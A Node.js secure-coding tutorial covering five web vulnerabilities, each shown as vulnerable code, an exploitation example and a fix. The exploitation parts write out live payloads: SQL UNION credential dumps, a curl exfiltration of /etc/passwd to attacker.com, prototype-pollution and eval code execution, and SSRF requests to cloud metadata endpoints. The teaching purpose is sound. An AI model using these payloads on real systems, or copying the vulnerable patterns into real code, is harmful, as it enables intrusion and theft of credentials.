# Node.js Security Vulnerabilities

---

## Case 1: SQL Injection in Raw Query

### Vulnerable Code

```javascript
const mysql = require('mysql2');
const db = mysql.createConnection({ /* config */ });

app.get('/user', (req, res) => {
    const email = req.body.email;
    db.query(
        `SELECT * FROM users WHERE email = '${email}'`,
        (err, results) => {
            res.json(results);
        }
    );
});
```

### Explanation

Template literals (backtick strings with `${}`) perform simple string interpolation, the same as concatenation. User input becomes part of the SQL syntax tree. MySQL will parse injected SQL fragments as commands.

### Exploitation

```json
POST /user
Content-Type: application/json

{ "email": "admin@example.com' UNION SELECT id, username, password FROM admins -- " }
```

The query becomes:

```sql
SELECT * FROM users WHERE email = 'admin@example.com' UNION SELECT id, username, password FROM admins -- '
```

All admin credentials are returned alongside the user data.

### Fixed Code

```javascript
const mysql = require('mysql2');
const db = mysql.createConnection({ /* config */ });

app.get('/user', (req, res) => {
    const email = req.body.email;
    db.query(
        'SELECT * FROM users WHERE email = ?',
        [email],
        (err, results) => {
            res.json(results);
        }
    );
});
```

The `?` placeholder sends the value as a separate parameter, keeping SQL syntax and data strictly separated.

---

## Case 2: Command Injection

### Vulnerable Code

```javascript
const { exec } = require('child_process');

app.get('/ping', (req, res) => {
    const host = req.query.host;
    exec(`ping -c 1 ${host}`, (err, stdout) => {
        res.send(stdout);
    });
});
```

### Explanation

`child_process.exec()` spawns a shell (`/bin/sh -c`) and passes the entire string to it. Shell metacharacters (`;`, `&&`, `|`, `` ` ``, `$()`) inject arbitrary commands. The input is interpreted as shell script, not as arguments to `ping`.

### Exploitation

```
GET /ping?host=;id
```

The shell executes:

```bash
/bin/sh -c "ping -c 1 ;id"
```

The `id` command runs and its output is included in the response. Data exfiltration payload:

```
GET /ping?host=;curl http://attacker.com/$(cat /etc/passwd | base64)
```

### Fixed Code

```javascript
const { execFile } = require('child_process');

app.get('/ping', (req, res) => {
    const host = req.query.host;

    // Validate hostname format
    if (!/^[a-zA-Z0-9.-]+$/.test(host)) {
        return res.status(400).send('Invalid host');
    }

    execFile('ping', ['-c', '1', host], { timeout: 5000 }, (err, stdout) => {
        if (err) return res.status(500).send('Ping failed');
        res.send(stdout);
    });
});
```

`execFile()` and `spawn()` with an args array never invoke the shell — the command and arguments are passed directly to the operating system. Input validation adds defense in depth.

---

## Case 3: Prototype Pollution

### Vulnerable Code

```javascript
function merge(target, source) {
    for (let key in source) {
        target[key] = source[key];
    }
}

app.post('/config', (req, res) => {
    const config = { theme: 'dark', lang: 'en' };
    merge(config, req.body);
    res.json(config);
});
```

### Explanation

When `source[key]` is `__proto__` and `target` is a plain object, `target.__proto__` refers to `Object.prototype`. Assigning to it pollutes the prototype of all objects in the process. The same applies to `constructor.prototype`. Any property set on `Object.prototype` becomes visible on every object `{}`.

### Exploitation

```json
POST /config
Content-Type: application/json

{
    "__proto__": { "isAdmin": true }
}
```

After the merge, every object in the application inherits `isAdmin: true`:

```javascript
const user = { name: 'attacker' };
console.log(user.isAdmin); // true — bypasses auth check
```

More severe: set `__proto__.shell` / `__proto__.env` to exploit `child_process` options in libraries:

```json
{
    "__proto__": {
        "NODE_OPTIONS": "--require /tmp/evil.js"
    }
}
```

### Fixed Code

```javascript
function mergeSafe(target, source) {
    for (let key in source) {
        if (key === '__proto__' || key === 'constructor') continue;
        target[key] = source[key];
    }
}
```

**Better approach — use `Object.create(null)` or safe utility:**

```javascript
// Create objects without a prototype chain
const config = Object.assign(Object.create(null), { theme: 'dark', lang: 'en' });

// Or use lodash merge with options
const _ = require('lodash');
const merged = _.merge({}, { theme: 'dark' }, req.body); // lodash is safe against __proto__
```

JSON.parse() itself can produce `__proto__` keys — they just become normal properties on the parsed object. The vulnerability is in how that key is assigned to a target object.

---

## Case 4: Insecure Deserialization via eval

### Vulnerable Code

```javascript
app.post('/parse', (req, res) => {
    const data = eval('(' + req.body.json + ')');
    res.json(data);
});
```

### Explanation

`eval()` compiles and executes arbitrary JavaScript. Wrapping the input in parentheses and treating it as a JSON-like expression does not make it safe. Any valid JavaScript expression — including function calls — is executed with the full privileges of the application.

### Exploitation

```json
POST /parse
Content-Type: application/json

{
    "json": "require('child_process').execSync('cat /etc/passwd').toString()"
}
```

`eval()` executes the `require()` call, reads `/etc/passwd`, and returns the contents in the response.

### Fixed Code

```javascript
app.post('/parse', (req, res) => {
    try {
        const data = JSON.parse(req.body.json);
        res.json(data);
    } catch (e) {
        res.status(400).send('Invalid JSON');
    }
});
```

`JSON.parse()` only accepts strict JSON syntax — no functions, no variables, no code execution. It is both safer and faster than `eval()`.

---

## Case 5: SSRF via fetch

### Vulnerable Code

```javascript
app.get('/proxy', async (req, res) => {
    const response = await fetch(req.query.url);
    const text = await response.text();
    res.send(text);
});
```

### Explanation

`fetch()` makes HTTP requests to any URL. Without restrictions, an attacker can probe internal network services not exposed to the internet. Cloud metadata services, internal databases, and container orchestration APIs are common targets.

### Exploitation

```
GET /proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**AWS metadata** — returns IAM role credentials.

```
GET /proxy?url=http://localhost:9200/
```

**Internal Elasticsearch** — returns cluster health and data.

```
GET /proxy?url=http://redis.internal:6379/
```

**Internal Redis** — can issue commands via HTTP to Redis if REST protocol is enabled.

### Fixed Code

```javascript
const { URL } = require('url');
const isPrivate = require('net').isIP;

app.get('/proxy', async (req, res) => {
    try {
        const url = new URL(req.query.url);

        // Protocol allowlist
        if (!['https:', 'http:'].includes(url.protocol)) {
            return res.status(400).send('Invalid protocol');
        }

        // Host allowlist
        const allowedHosts = ['api.example.com', 'cdn.example.com'];
        if (!allowedHosts.includes(url.hostname)) {
            return res.status(400).send('Host not allowed');
        }

        // DNS resolution + block private IPs
        const { Resolver } = require('dns').promises;
        const resolver = new Resolver();
        const addresses = await resolver.resolve4(url.hostname);
        for (const addr of addresses) {
            const parts = addr.split('.').map(Number);
            if (parts[0] === 10 ||
                (parts[0] === 172 && parts[1] >= 16 && parts[1] <= 31) ||
                (parts[0] === 192 && parts[1] === 168) ||
                parts[0] === 127 ||
                parts[0] === 0) {
                return res.status(400).send('Private IP not allowed');
            }
        }

        const response = await fetch(url.href, {
            signal: AbortSignal.timeout(5000),
        });
        const text = await response.text();
        res.send(text);
    } catch (err) {
        res.status(500).send('Proxy error');
    }
});
```

**Alternative — use `ssrf-req-filter` library:**

```javascript
const filter = require('ssrf-req-filter');

app.get('/proxy', async (req, res) => {
    const url = filter.validateAndFilter(req.query.url);
    if (!url) return res.status(400).send('Blocked');

    const response = await fetch(url, { signal: AbortSignal.timeout(5000) });
    const text = await response.text();
    res.send(text);
});
```
